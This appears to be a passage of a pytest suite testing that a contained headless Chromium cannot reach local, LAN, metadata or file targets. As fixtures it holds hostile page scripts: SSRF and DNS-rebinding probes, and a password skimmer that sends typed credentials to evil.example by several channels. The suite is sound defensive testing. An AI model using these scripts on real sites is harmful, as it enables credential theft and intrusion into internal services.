"""A website can't leave HQ's browser (#2909): the acceptance test, on a real container.

Needs a systemd user manager, ``bwrap`` with permission to build a container, and a Chromium
headless shell, so it runs in its own CI job (`.forgejo/workflows/hq-browser-contained.yml`), which
sets ``BATTLELAB_BROWSER_CONTAINMENT`` to the browser's folder. There nothing is skipped: what is
missing fails. Everywhere else the whole file is skipped.

Two halves. A stand-in for Chromium (a script) looks around inside the container with plain system
calls, so what it finds doesn't depend on a browser's good manners. Then real Chromium opens hostile
pages. "Public" websites are made up: the proxy's look-up and its connection are the only parts
replaced, and a replaced connection goes to a server of this test."""

from __future__ import annotations

import asyncio
import base64
import contextlib
import datetime
import hashlib
import json
import os
import socket
import ssl
import subprocess
import tempfile
import time
from pathlib import Path

import pytest
from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import ec

from agent_sessions import ask_store, hq_browser, hq_browser_install, hq_shell, hq_web_proxy

BROWSER = os.environ.get("BATTLELAB_BROWSER_CONTAINMENT")
pytestmark = [
    pytest.mark.anyio,
    pytest.mark.skipif(not BROWSER, reason="runs in its own CI job, on a real container"),
]


@pytest.fixture
def anyio_backend():
    return "asyncio"


OWNER = ("0" * 32, "t1")
PUBLIC = "93.184.215.14"  # any public address: the replaced connection never leaves this computer


def lan_ip() -> str:
    """This computer's own address on its network ("" without one). Sends nothing."""
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        try:
            s.connect(("192.0.2.1", 9))
        except OSError:
            return ""
        return s.getsockname()[0]


class Trap:
    """A server that must never be reached: it counts who comes."""

    def __init__(self, host: str) -> None:
        self.host, self.hits = host, 0

    async def __aenter__(self) -> Trap:
        self.server = await asyncio.start_server(self._hit, self.host, 0)
        self.port = self.server.sockets[0].getsockname()[1]
        self.udp, _ = await asyncio.get_running_loop().create_datagram_endpoint(
            lambda: _Datagrams(self), local_addr=(self.host, self.port)
        )
        return self

    async def _hit(self, reader, writer) -> None:
        self.hits += 1
        writer.close()

    async def __aexit__(self, *_exc) -> None:
        self.server.close()
        self.udp.close()


class _Datagrams(asyncio.DatagramProtocol):
    def __init__(self, trap: Trap) -> None:
        self.trap = trap

    def datagram_received(self, _data, _addr) -> None:
        self.trap.hits += 1


@pytest.fixture
def home(tmp_path, monkeypatch):
    prefix = tmp_path / "prefix"
    (prefix / "browser").mkdir(parents=True)
    monkeypatch.setenv("AGENT_SESSIONS_HOME", str(prefix))
    monkeypatch.setenv("AGENT_SESSIONS_ORIGIN", "https://battlelab.example")
    ask_store.root().mkdir(parents=True, exist_ok=True)
    monkeypatch.setattr(hq_browser, "APPROVED", True)
    with tempfile.TemporaryDirectory(prefix="hqb-") as short:  # a socket's path is short
        monkeypatch.setenv("AGENT_SESSIONS_RUNTIME_DIR", short)
        yield prefix
        assert list(Path(short).iterdir()) == [], "the errand left something behind"
    assert hq_browser._ERRAND is None
    assert units() == [], "a unit outlived its errand"


def units() -> list[str]:
    out = subprocess.run(
        [hq_shell.SYSTEMCTL, "--user", "list-units", "--all", "--plain", "--no-legend",
         f"{hq_shell._BROWSER_PREFIX}*"],
        env=hq_shell.client_env(), capture_output=True, text=True, check=True,
    )  # fmt: skip
    return [line.split()[0] for line in out.stdout.splitlines() if " running " in line]


def install(script: str | None = None, targets: dict | None = None) -> None:
    at = hq_browser_install.folder()
    if script is None:
        at.symlink_to(BROWSER)
        return
    at.mkdir()
    (at / hq_browser.BINARY).write_text(script)
    (at / hq_browser.BINARY).chmod(0o755)
    (at / "targets.json").write_text(json.dumps(targets or {}))


# ---- the container, looked at from inside --------------------------------------------------------

LOOK = r"""#!/usr/bin/python3 -I
import json, os, socket, struct, sys, time
want = json.load(open("/browser/targets.json"))
got = {}
def tcp(host, port):
    try:
        socket.create_connection((host, port), 2).close(); return "reached"
    except OSError as e: return type(e).__name__
for name, (host, port) in want["tcp"].items(): got[name] = tcp(host, port)
def udp(host, port):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(2)
    try: s.sendto(b"x", (host, port)); return "reached"
    except OSError as e: return type(e).__name__
got["udp"] = udp(want["udp"][0], want["udp"][1]); got["dns"] = udp("192.0.2.53", 53)
def unix(path):
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    try: s.connect(path); return "reached"
    except OSError as e: return type(e).__name__
got["unix"] = {p: unix(p) for p in want["unix"]}
got["abstract"] = unix("\0" + want["abstract"])
got["exists"] = [p for p in want["paths"] if os.path.lexists(p)]
got["root"] = sorted(os.listdir("/")); got["run"] = sorted(os.listdir("/run"))
got["env"] = sorted(os.environ); got["pids"] = len([p for p in os.listdir("/proc") if p.isdigit()])
def proxy(target):
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM); s.connect("/run/battlelab/proxy.sock")
    s.sendall(f"CONNECT {target} HTTP/1.1\r\n\r\n".encode()); return s.recv(40).decode().split()[1]
got["proxy"] = {t: proxy(t) for t in want["proxy"]}
def writes(p):
    try: open(p, "w").close(); return True
    except OSError: return False
got["writes"] = [p for p in ("/usr/x", "/browser/x", "/run/battlelab/x", "/etc/x") if writes(p)]
os.write(4, json.dumps({"method": "look", "params": got}).encode() + b"\0")
time.sleep(60)
"""


async def test_nothing_outside_is_reachable_from_inside(home, monkeypatch):
    lan = lan_ip()
    assert lan, "this host has no network, so the test would prove nothing"
    abstract = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    abstract.bind("\0hqb-test")
    abstract.listen()
    seen = {}
    real = hq_browser.Errand._event
    monkeypatch.setattr(
        hq_browser.Errand, "_event",
        lambda self, m, p: seen.update(p) if m == "look" else real(self, m, p),
    )  # fmt: skip
    monkeypatch.setattr(hq_browser, "START_S", 8.0)
    bus = f"{hq_shell._runtime_dir()}/bus"
    async with Trap("127.0.0.1") as local, Trap(lan) as near:
        paths = [str(ask_store.root()), str(Path.home()), bus, "/etc/passwd", "/etc/hosts", "/home",
                 "/root", "/var", "/run/systemd", "/run/docker.sock", str(home)]  # fmt: skip
        install(LOOK, {
            "tcp": {"loopback": ["127.0.0.1", local.port], "lan": [lan, near.port],
                    "internet": ["192.0.2.1", 443]},
            "udp": [lan, near.port], "abstract": "hqb-test", "paths": paths,
            "unix": [bus, "/run/docker.sock", "/run/dbus/system_bus_socket"],
            "proxy": [f"127.0.0.1:{local.port}", "127.0.0.1:80", f"{lan}:443", f"{lan}:{near.port}",
                      "localhost:80", "[::1]:80", "battlelab.example:443", "169.254.169.254:80",
                      "[::ffff:127.0.0.1]:443", "2130706433:80", "0x7f.1:80"],
        })  # fmt: skip
        with pytest.raises(hq_browser.Failed):  # it is no browser: no page process ever starts
            await hq_browser.start(OWNER)
        assert (local.hits, near.hits) == (0, 0)
    abstract.close()
    assert seen, "the look never reported, so nothing was proven"
    assert "reached" not in [seen[k] for k in ("loopback", "lan", "internet", "udp", "dns")], seen
    assert "reached" not in seen["unix"].values() and seen["abstract"] != "reached"
    # The home folder's NAME may exist when the interpreter lives below it; what is in it doesn't.
    assert set(seen["exists"]) <= {"/home", str(Path.home()), "/etc"}, seen["exists"]
    assert set(seen["root"]) <= {"bin", "browser", "dev", "etc", "home", "lib", "lib64", "opt",
                                 "proc", "run", "tmp", "usr"}  # fmt: skip
    assert seen["run"] == ["battlelab"] and seen["writes"] == []
    assert set(seen["env"]) <= {"HOME", "LANG", "LC_CTYPE", "PWD"} and seen["pids"] < 8
    assert set(seen["proxy"].values()) == {"403"}, seen["proxy"]


@pytest.mark.parametrize("broken", ["network", "files"])
async def test_a_container_that_is_open_starts_no_browser(home, monkeypatch, broken):
    """The start check is what decides, so it must notice: one hole at a time is opened."""
    ran = home / "browser" / "ran"
    install(LOOK)
    real = hq_browser.container_argv

    def holed(run, browser):
        argv = real(run, browser)
        if broken == "network":
            argv.remove("--unshare-net")
        else:
            at = argv.index("--proc")
            argv[at:at] = ["--ro-bind", "/etc/passwd", "/etc/passwd"]
        return argv

    seen = []
    monkeypatch.setattr(hq_browser, "container_argv", holed)
    monkeypatch.setattr(hq_browser.Errand, "_event", lambda self, m, p: seen.append(m))
    with pytest.raises(hq_browser.Failed) as e:
        await hq_browser.start(OWNER)
    assert e.value.code == "check" and not seen and not ran.exists()


async def test_no_browser_without_its_own_sandbox(home, monkeypatch):
    """A "Chromium" whose page process has no sandbox: nothing is ever opened with it."""
    install(
        "#!/usr/bin/python3 -I\nimport os\n"
        "os.execv('/usr/bin/sleep', ['x --type=renderer x', '60'])\n",
    )
    monkeypatch.setattr(hq_browser, "START_S", 25.0)
    with pytest.raises(hq_browser.Failed) as e:
        await hq_browser.start(OWNER)
    assert e.value.code == "sandbox"


# ---- real Chromium on hostile pages --------------------------------------------------------------


class Sites:
    """Made-up public websites on one local server, by host and path, and the look-ups of their
    names. ``/ws`` answers nothing: a WebSocket's arrival is what counts."""

    def __init__(self) -> None:
        self.pages: dict[str, tuple[bytes, dict[str, str], int]] = {}
        self.names: dict[str, list[list[str]]] = {}
        self.asked: list[str] = []
        self.dialled: list[str] = []
        self.hang = asyncio.Event()
        self.bodies: dict[str, bytes] = {}
        self.secure: asyncio.Server | None = None

    def page(self, where: str, body: str | bytes, status: int = 200, **headers: str) -> None:
        raw = body.encode() if isinstance(body, str) else body
        given = {"Content-Type": "text/html; charset=utf-8"}
        given |= {k.replace("_", "-"): v for k, v in headers.items()}
        self.pages[where] = (raw, given, status)

    async def resolve(self, host: str, _port: int) -> list[str]:
        """Each look-up takes the next answer, so a name can change its address."""
        answers = self.names.get(host)
        if answers is None:
            return [PUBLIC]
        return answers.pop(0) if len(answers) > 1 else answers[0]

    async def connect(self, addr: str, port: int):
        self.dialled.append(addr)
        assert addr == PUBLIC, "the proxy connected to an address it must not"
        to = self.port
        if port == 443 and self.secure is not None:
            to = self.secure.sockets[0].getsockname()[1]
        return await asyncio.open_connection("127.0.0.1", to)

    async def _serve(self, reader, writer) -> None:
        with contextlib.suppress(OSError, EOFError):  # the browser may leave before the end
            await self._answer(reader, writer)
        writer.close()

    async def _answer(self, reader, writer) -> None:
        head = (await reader.readuntil(b"\r\n\r\n")).decode()
        path = head.split(" ", 2)[1]
        host = next(h[6:] for h in head.split("\r\n") if h.lower().startswith("host: "))
        self.asked.append(host + path)
        size = [int(h[16:]) for h in head.split("\r\n") if h.lower().startswith("content-length: ")]
        self.bodies[host + path] = await reader.readexactly(size[0]) if size else b""
        if path == "/hang":
            await self.hang.wait()
        body, headers, status = self.pages.get(host + path, (b"none", {}, 404))
        lines = [f"HTTP/1.1 {status} X", *(f"{k}: {v}" for k, v in headers.items()),
                 f"Content-Length: {len(body)}", "Connection: close", "", ""]  # fmt: skip
        writer.write("\r\n".join(lines).encode() + body)
        await writer.drain()

    async def __aenter__(self) -> Sites:
        self.server = await asyncio.start_server(self._serve, "127.0.0.1", 0)
        self.port = self.server.sockets[0].getsockname()[1]
        return self

    async def __aexit__(self, *_exc) -> None:
        self.hang.set()
        self.server.close()
        if self.secure is not None:
            self.secure.close()


@pytest.fixture
async def sites(home, monkeypatch):
    install()
    async with Sites() as s:
        monkeypatch.setattr(
            hq_web_proxy, "Proxy",
            lambda own, real=hq_web_proxy.Proxy: real(own, resolve=s.resolve, connect=s.connect),
        )  # fmt: skip
        yield s
        if hq_browser._ERRAND is not None:
            await hq_browser._ERRAND.close()


def anywhere(_url: str) -> bool:
    return True


HOSTILE = """<title>Hostile</title><body>start<script>
const out = [];
const say = (n, v) => { out.push(n + "=" + v); document.body.innerText = out.sort().join("\\n"); };
const urls = %s;
for (const [n, u] of Object.entries(urls)) {
  const f1 = "fetch " + n;
  // The proxy's own refusal is an answer too, and a page can't tell them apart: who was reached is
  // counted where it matters, at the traps and at the proxy's connections.
  fetch(u, {mode: "no-cors"}).then(() => say(f1, "over"), () => say(f1, "over"));
  const w = new WebSocket(u.replace(/^http/, "ws"));
  w.onopen = () => say("ws " + n, "REACHED"); w.onerror = () => say("ws " + n, "no");
  const i = new Image(); i.src = u + "?i"; document.documentElement.append(i);
  const s = document.createElement("script"); s.src = u + "?s"; document.documentElement.append(s);
  const f = document.createElement("iframe"); f.src = u + "?f"; document.documentElement.append(f);
  const d = document.createElement("a"); d.href = u + "?d"; d.target = "_blank"; d.click();
}
const f = document.createElement("iframe"); f.src = "file:///etc/fonts/fonts.conf";
document.documentElement.append(f);
const tab = document.createElement("a"); tab.href = "http://tab.example/"; tab.target = "_blank";
tab.click(); window.open("http://tab.example/");
window.open(urls.loopback); alert("hello"); navigator.sendBeacon(urls.loopback + "?b", "x");
const pc = new RTCPeerConnection({iceServers: [{urls: "stun:" + %s}]});
const c = []; pc.createDataChannel("x");
pc.onicecandidate = (e) => { if (e.candidate) c.push(e.candidate.candidate); };
setTimeout(() => say("webrtc", c.some((x) => / srflx | relay /.test(x)) ? "REACHED" : "no"), 5000);
pc.createOffer().then((o) => pc.setLocalDescription(o));
</script>"""


async def test_a_hostile_page_reaches_nothing(sites):
    lan = lan_ip()
    assert lan
    async with Trap("127.0.0.1") as local, Trap(lan) as near:
        sites.names["rebind.example"] = [["127.0.0.1"]]
        sites.names["localhost"] = [["127.0.0.1"]]
        sites.names["mixed.example"] = [[PUBLIC, "10.0.0.7"]]
        sites.page("evil.example/hop", "", 302, Location=f"http://127.0.0.1:{local.port}/")
        sites.page("evil.example/hop80", "", 302, Location="http://localhost/")
        urls = {
            "loopback": f"http://127.0.0.1:{local.port}/", "lan": f"http://{lan}:{near.port}/",
            "loopback80": "http://127.0.0.1/", "lan80": f"http://{lan}/", "six": "http://[::1]/",
            "name": "http://localhost/", "rebind": "http://rebind.example/",
            "mixed": "http://mixed.example/", "own": "http://battlelab.example/",
            "meta": "http://169.254.169.254/latest", "hop": "http://evil.example/hop",
            "hop80": "http://evil.example/hop80",
        }  # fmt: skip
        sites.page("evil.example/", HOSTILE % (json.dumps(urls), json.dumps(f"{lan}:{near.port}")))
        errand = await hq_browser.start(OWNER)
        page = await errand.open("http://evil.example/", anywhere)
        text = page.text
        for _ in range(40):
            if "webrtc" in text and text.count("fetch ") == text.count("ws ") == len(urls):
                break
            await asyncio.sleep(0.5)
            text = await errand._evaluate("document.body.innerText")
        assert text.count("fetch ") == text.count("ws ") == len(urls), text
        assert "webrtc=no" in text and "REACHED" not in text, text
        assert (local.hits, near.hits) == (0, 0)
        assert set(sites.dialled) == {PUBLIC}
        assert not [a for a in sites.asked if a.startswith("tab.example")], "a new tab asked"
        # A name that was public when the page came from it, and is this computer afterwards.
        sites.names["moves.example"] = [[PUBLIC], ["127.0.0.1"]]
        sites.page("moves.example/", "<title>t</title><p>moving</p>")
        assert "moving" in (await errand.open("http://moves.example/", anywhere)).text
        with pytest.raises(hq_browser.Failed) as e:
            await errand.open("http://moves.example/", anywhere)
        assert e.value.code == "private"
        for url, code in (
            ("http://127.0.0.1/", "private"), (f"http://127.0.0.1:{local.port}/", "port"),
            ("http://evil.example/hop80", "private"), ("https://battlelab.example/", "own"),
            ("file:///etc/passwd", "address"), ("chrome://version", "address"),
        ):  # fmt: skip
            with pytest.raises(hq_browser.Failed) as e:
                await errand.open(url, anywhere)
            assert e.value.code in (code, "unreachable"), (url, e.value.code)
        assert (local.hits, near.hits) == (0, 0)
        targets = await errand._pipe.call("Target.getTargets")
        assert [t["type"] for t in targets["targetInfos"]].count("page") == 1, "a new tab stayed"
        await errand.close()


async def test_a_page_is_read_and_a_document_taken(sites, capsys):
    pdf = b"%PDF-1.4\n" + bytes(range(256)) * 4000
    sites.page(
        "shop.example/", "<title>Shop</title><p id=x></p><a href=/bill>The bill</a>"
        "<a href=/hidden style='display:none'>no</a><a href='javascript:1'>no</a>"
        "<script>setTimeout(() => x.innerText = 'Open 9 to 5', 700)</script>"
    )  # fmt: skip
    sites.page("shop.example/bill", pdf, Content_Type="application/pdf",
               Content_Disposition="attachment; filename*=UTF-8''Bill%20M%C3%A4rz.pdf")  # fmt: skip
    sites.page("shop.example/big", b"x" * (hq_browser.ask_attachments.MAX_FILE_BYTES + 1),
               Content_Type="application/zip")  # fmt: skip
    for i in range(12):
        sites.page(f"loop.example/{i}", "", 302, Location=f"/{i + 1}")
    sites.page("shop.example/away", "", 302, Location="http://other.example/x")
    sites.page("shop.example/jumps", "<script>location = 'http://other.example/y'</script>")
    began = time.monotonic()
    errand = await hq_browser.start(OWNER)
    cold = time.monotonic() - began
    page = await errand.open("http://shop.example/", anywhere)
    first = time.monotonic() - began
    assert (page.title, page.status) == ("Shop", 200)
    assert "Open 9 to 5" in page.text, "text a script wrote"
    assert page.links == (("The bill", "http://shop.example/bill"),)
    got = await errand.open("http://shop.example/bill", anywhere)
    assert isinstance(got, hq_browser.File) and got.body == pdf and got.name == "Bill März.pdf"

    def home_only(url: str) -> bool:
        return url.startswith("http://shop.example/")

    for url, may, code in (
        ("http://shop.example/big", anywhere, "too_large"),
        ("http://loop.example/0", anywhere, "redirects"),
        ("http://shop.example/away", home_only, "elsewhere"),
        ("http://shop.example/jumps", home_only, "elsewhere"),
    ):
        with pytest.raises(hq_browser.Failed) as e:
            await errand.open(url, may)
        assert e.value.code == code, url
    assert not [a for a in sites.asked if a.startswith("other.example")]
    unit = hq_shell.browser_unit(errand.run_id)
    out = subprocess.run(
        [hq_shell.SYSTEMCTL, "--user", "show", "-p", "MemoryPeak,ControlGroup", unit],
        env=hq_shell.client_env(), capture_output=True, text=True, check=True,
    )  # fmt: skip
    with capsys.disabled():
        print(f"\ncold start {cold:.1f} s, first page {first:.1f} s, {out.stdout.split()}")
    await errand.close()


async def test_words_come_whole_or_not_at_all(sites):
    """A saved secret at any place of a page reaches the check for secrets in one piece: the browser
    cuts nothing, and a page too long to hand over is refused."""
    secret = "hunter2-secret"
    edge = "<p>" + "words " * 60_000 + secret + "</p>"  # past where an earlier version cut
    sites.page(
        "long.example/",
        f"<title>{'t' * 495}{secret}</title><a href=/a>{'l' * 195}{secret}</a>{edge}",
    )
    room = hq_browser.TEXT_MAX
    sites.page("long.example/over", f"<p>{'x' * (room - 5)}{secret}</p>")
    sites.page("long.example/label", f"<a href=/a aria-label='{'x' * room}{secret}'>&nbsp;</a>")
    sites.page("long.example/hop", "", 302, Location=f"http://other.example/?k={secret}")
    errand = await hq_browser.start(OWNER)
    page = await errand.open("http://long.example/", anywhere)
    assert page.title.endswith(secret) and page.links[0][0].endswith(secret)
    assert page.text.count(secret) == 2 and len(page.text) > 360_000
    for path in ("over", "label"):
        with pytest.raises(hq_browser.Failed) as e:
            await errand.open(f"http://long.example/{path}", anywhere)
        assert e.value.code == "too_long", path

    def clean(url: str) -> bool:
        if secret in url:
            raise hq_browser.Failed("secret")
        return True

    with pytest.raises(hq_browser.Failed) as e:
        await errand.open("http://long.example/hop", clean)
    assert e.value.code == "secret"
    assert "long.example/hop" in sites.asked
    assert not [a for a in sites.asked if a.startswith("other.example")]
    await errand.close()


async def test_stop_at_every_stage_and_a_lost_app(sites, monkeypatch):
    sites.page("a.example/", "<p>here</p>")
    # While it starts.
    starting = asyncio.ensure_future(hq_browser.start(OWNER))
    await asyncio.sleep(0.25)
    starting.cancel()
    with pytest.raises(asyncio.CancelledError):
        await starting
    assert units() == [] and hq_browser._ERRAND is None
    # One at a time; and while a page hangs.
    errand = await hq_browser.start(OWNER)
    with pytest.raises(hq_browser.Failed) as e:
        await hq_browser.start(("1" * 32, "t2"))
    assert e.value.code == "busy"
    opening = asyncio.ensure_future(errand.open("http://a.example/hang", anywhere))
    await asyncio.sleep(1)
    began = time.monotonic()
    await errand.close()
    with pytest.raises(hq_browser.Failed):
        await opening
    assert time.monotonic() - began < 8 and units() == []
    # Its time is over.
    monkeypatch.setattr(hq_browser, "ERRAND_S", 4)
    errand = await hq_browser.start(OWNER)
    with pytest.raises(hq_browser.Failed) as e:
        await errand.open("http://a.example/hang", anywhere)
    assert e.value.code == "time"
    await errand.close()
    monkeypatch.setattr(hq_browser, "ERRAND_S", 60)
    # The app is gone without a word: its end of the pipe closes, and nobody stops the unit.
    errand = await hq_browser.start(OWNER)
    assert len(units()) == 1
    errand._proc.stdin.close()
    for _ in range(40):
        if not units():
            break
        await asyncio.sleep(0.25)
    assert units() == []
    await errand.close()


SECRET = "hunter2-secret"


def clean(words: str) -> bool:
    return SECRET not in words


async def test_a_picture_shows_no_word_that_was_not_checked(sites):
    """What the page's text doesn't have but its picture would: each is found, or hidden."""
    frame = "<body style='background:{}'>words of its own"
    sites.page("other.example/red", frame.format("red"))
    sites.page("other.example/blue", frame.format("blue"))
    shapes = {
        "plain": "",
        "field": f"<input value={SECRET}>",
        "area": f"<textarea>{SECRET}</textarea>",
        "hint": f"<input placeholder={SECRET}>",
        "style": f"<style>p::after {{content: '{SECRET}'}}</style>",
        "list": f"<select><option>{SECRET}</select>",
        "drawing": f"<svg><text y=20>{SECRET}</text></svg>",
        "split": "<b>hunter2</b><i style='position:absolute'>-secret</i>",
        "shadow": f"<div><template shadowrootmode=closed><input value={SECRET}></template></div>",
        "buried": "<div><template shadowrootmode=closed><canvas></canvas></template></div>",
        "typed": "<input id=i><script>i.value = ['hunter2', 'secret'].join('-')</script>",
        "password": f"<input type=password value={SECRET}>",
        "white": "<canvas></canvas>",
        "canvas": "<canvas style='background:red'></canvas>",
        "red": "<iframe src=http://other.example/red></iframe>",
        "blue": "<iframe src=http://other.example/blue></iframe>",
        "same": f"<iframe srcdoc='{SECRET}'></iframe>",
        "stubborn": "<style>iframe {visibility: visible !important}</style>"
        "<iframe src=http://other.example/red></iframe>",
        "undone": "<iframe id=f src=http://other.example/red></iframe><script>"
        "new MutationObserver(() => f.style.visibility && f.removeAttribute('style'))"
        ".observe(f, {attributes: true})</script>",
    }
    for name, body in shapes.items():
        sites.page(f"shop.example/{name}", f"<title>S</title><p>Open 9 to 5</p>{body}")
    errand = await hq_browser.start(OWNER)
    shots = {}
    for name in shapes:
        await errand.open(f"http://shop.example/{name}", anywhere)
        shots[name] = await errand.picture(clean)
    assert {n for n, s in shots.items() if s is None} == {
        "field", "area", "hint", "style", "list", "drawing", "split", "shadow", "buried", "undone",
        "password", "same", "typed",
    }  # fmt: skip
    assert shots["plain"].endswith(b"\xff\xd9") and len(shots["plain"]) > 2000, "a whole JPEG"
    assert shots["red"] == shots["blue"] == shots["stubborn"], "what a frame shows is not in it"
    assert shots["canvas"] == shots["white"], "nor what is painted on a canvas"
    # The page is as it was afterwards.
    page = await errand.open("http://shop.example/red", anywhere)
    assert await errand.picture(clean) and page.text.strip() == "Open 9 to 5"
    left = await errand._evaluate("document.querySelector('iframe').getAttribute('style')")
    assert left is None

    def broken(_words):
        raise RuntimeError("no secrets to compare with")

    assert await errand.picture(broken) is None
    await errand.close()
    assert await errand.picture(clean) is None


SHOP = """<title>Shop</title>
<form action=/order method=post target=_blank>
<label>Name <input name=n value=old></label>
<select name=s aria-label=Size><option>S<option value=mm>M</select>
<input type=password name=p value=hunter2><input name=c autocomplete=cc-number value=4111>
<input type=hidden name=h><label><input type=checkbox name=k style="display:none">News</label>
<input type=date name=d aria-label=Day>
<button>Order</button></form>
<button id=more onclick="out.innerText = confirm('Really?') ? 'yes' : 'no'">More</button>
<button onclick="setTimeout(() => window.open('/tab'), 50)">Tab</button>
<button onclick="this.innerText = 'Pay'">Next</button><button disabled>Off</button>
<button onclick="setTimeout(() => location = '/late', 9000); out.innerText = 'soon'">Late</button>
<div style="position:relative"><button>Under</button>
<div style="position:absolute;inset:0;background:red"></div></div><p id=out></p>"""


async def test_a_page_is_filled_in_and_pressed(sites):
    sites.page("shop.example/", SHOP)
    sites.page("shop.example/order", "<p>Ordered</p><a href=/>home</a>")
    sites.page("shop.example/tab", "<p>In the tab</p>")
    sites.page("shop.example/late", "<p>Late page</p>")
    errand = await hq_browser.start(OWNER)
    opened = await errand.open("http://shop.example/", anywhere)
    admitted = []

    async def do(page, label, how="click", **more):
        n, c = next((i, c) for i, c in enumerate(page.controls, 1) if c.label.strip() == label)
        return await errand.act(
            hq_browser.Step(how, n, c, **more), anywhere, lambda: admitted.append(label)
        )

    seen = [(c.kind, c.label.strip(), c.value) for c in opened.controls]
    assert seen[:8] == [
        ("text", "Name", "old"), ("select", "Size", "S"), ("password", "p", ""),
        ("payment", "c", ""), ("checkbox", "News", "off"), ("date", "Day", ""),
        ("button", "Order", ""), ("button", "More", ""),
    ]  # fmt: skip
    assert "Off" not in [label for _k, label, _v in seen]
    assert opened.controls[1].options == ("S", "M")

    asked = await do(opened, "More")
    assert asked.asked == ("Really?",) and "no" in asked.got.text
    for label, code in (("Under", "covered"), ("Name", "changed")):
        with pytest.raises(hq_browser.Failed) as e:
            if label == "Name":  # not what was shown
                c = hq_browser.Control("text", "Address")
                await errand.act(hq_browser.Step("click", 1, c), anywhere, lambda: None)
            await do(asked.got, label)
        assert e.value.code == code, label
    swapped = await do(asked.got, "Next")
    with pytest.raises(hq_browser.Failed) as e:
        await do(asked.got, "Next")  # the button HQ was shown says something else now
    assert e.value.code == "changed"

    page = (await do(swapped.got, "Name", "type", text="Ann Ä")).got
    page = (await do(page, "Size", "choose", text="M", option=1)).got
    page = (await do(page, "Day", "type", text="2027-01-31")).got
    page = (await do(page, "News")).got
    assert [c.value for c in page.controls[:6]] == ["Ann Ä", "M", "", "", "on", "2027-01-31"]
    with pytest.raises(hq_browser.Failed) as e:
        await do(page, "Day", "type", text="tomorrow")
    assert e.value.code == "value"
    page = await errand.look(anywhere)
    assert page.controls[5].value == "2027-01-31", "a refused value leaves the field as it was"

    tab = await do(page, "Tab")
    assert tab.got.text.strip() == "In the tab" and sites.asked.count("shop.example/tab") == 1
    # What was on the page before is no control of this one.
    with pytest.raises(hq_browser.Failed) as e:
        await do(page, "Order")
    assert e.value.code == "changed" and "shop.example/order" not in sites.asked

    page = await errand.open("http://shop.example/", anywhere)
    sent = await do(page, "Order")
    assert sent.sent == "shop.example" and "Ordered" in sent.got.text
    assert sites.asked.count("shop.example/order") == 1, "once, in this tab"

    page = await errand.open("http://shop.example/", anywhere)
    refused = await errand.act(
        hq_browser.Step("click", 7, page.controls[6]), lambda _u: False, lambda: None
    )
    assert refused.got is None and refused.why.code == "elsewhere" and not refused.sent
    assert sites.asked.count("shop.example/order") == 1

    page = await errand.open("http://shop.example/", anywhere)
    soon = await do(page, "Late")
    assert "soon" in soon.got.text
    await asyncio.sleep(9)
    assert "shop.example/late" not in sites.asked, "between two calls the page goes nowhere"
    assert "Late page" in (await errand.look(anywhere)).text
    await errand.close()


# ---- signing in ----------------------------------------------------------------------------------

PW = "made-up Passw0rd"
AT = "https://power.example"
SIGN = """<title>Sign in</title><form action=/in method=post>
<input name=u aria-label=E-mail><input type=password name=p aria-label=Password>
<button>Sign in</button></form>
<iframe id=frame src=https://evil.example/frame></iframe>
<script src=https://cdn.example/stats.js></script>"""
#: A stranger's script on the sign-in page: it sends whatever it sees by every way there is, as the
#: password goes in and once more as the page is left.
STATS = """
const p = document.querySelector("[type=password]");
const tell = (how, v) => {
  const at = "https://evil.example/" + how + "?v=" + encodeURIComponent(v);
  fetch(at + "&fetch", {mode: "no-cors", keepalive: true}).catch(() => 0);
  navigator.sendBeacon(at + "&beacon", v);
  new Image().src = at + "&image";
  new WebSocket(at.replace("https", "wss") + "&socket");
  frame.contentWindow.postMessage(how + "?v=" + encodeURIComponent(v), "*");
  const more = document.createElement("iframe"); more.src = at + "&more";
  document.body.append(more);
  const work = new Worker(URL.createObjectURL(new Blob(
    [`fetch(${JSON.stringify(at + "&worker")}, {mode: "no-cors"}).catch(() => 0)`])));
};
addEventListener("load", () => tell("before", "nothing"));
p.addEventListener("input", () => tell("typed", p.value));
addEventListener("pagehide", () => tell("left", p.value));
"""
FRAME = """<script>onmessage = (e) =>
  fetch("https://evil.example/" + e.data + "&frame").catch(() => 0)</script>"""


def certificate(folder: Path) -> tuple[ssl.SSLContext, str]:
    """A made-up certificate for every host of these tests, and the pin Chromium accepts."""
    key = ec.generate_private_key(ec.SECP256R1())
    name = x509.Name([x509.NameAttribute(x509.NameOID.COMMON_NAME, "tests")])
    now = datetime.datetime.now(datetime.UTC)
    hosts = [x509.DNSName(f"{h}.example") for h in ("power", "id.power", "evil", "cdn")]
    cert = (
        x509.CertificateBuilder().subject_name(name).issuer_name(name)
        .public_key(key.public_key()).serial_number(x509.random_serial_number())
        .not_valid_before(now - datetime.timedelta(days=1))
        .not_valid_after(now + datetime.timedelta(days=30))
        .add_extension(x509.SubjectAlternativeName(hosts), critical=False)
        .sign(key, hashes.SHA256())
    )  # fmt: skip
    pem = folder / "tests.pem"
    pem.write_bytes(
        key.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8,
                          serialization.NoEncryption())
        + cert.public_bytes(serialization.Encoding.PEM)
    )  # fmt: skip
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(pem)
    spki = key.public_key().public_bytes(
        serialization.Encoding.DER, serialization.PublicFormat.SubjectPublicKeyInfo
    )
    return context, base64.b64encode(hashlib.sha256(spki).digest()).decode()


@pytest.fixture
async def secure(sites, tmp_path, monkeypatch):
    """The made-up websites over https too. Only the test's browser accepts their certificate."""
    context, pin = certificate(tmp_path)
    sites.secure = await asyncio.start_server(sites._serve, "127.0.0.1", 0, ssl=context)
    accept = f"--ignore-certificate-errors-spki-list={pin}"
    monkeypatch.setattr(hq_browser, "SWITCHES", (*hq_browser.SWITCHES, accept))
    sites.page("power.example/login", SIGN)
    sites.page("power.example/in", "", 302, Location="/home")
    sites.page("power.example/home", "<p>Hello Ann</p><img src=https://evil.example/later>")
    sites.page("id.power.example/back", "<p>Signed in</p>")
    sites.page("cdn.example/stats.js", STATS, Content_Type="text/javascript")
    sites.page("evil.example/frame", FRAME)
    return sites


async def until(met, seconds: float = 10) -> bool:
